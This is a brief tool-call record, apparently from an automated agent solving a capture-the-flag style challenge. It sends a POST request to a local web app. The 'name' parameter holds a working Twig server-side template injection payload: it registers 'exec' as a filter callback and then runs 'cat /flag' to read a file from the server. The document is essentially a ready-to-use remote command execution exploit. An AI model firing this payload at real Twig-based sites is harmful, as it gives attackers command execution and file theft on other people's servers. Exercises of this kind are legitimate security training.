# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response contains flag string from cat /flag via registerUndefinedFilterCallback with single quotes","directly_call_identifier":"twig_ssti_single_quote_cve2016_5732","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

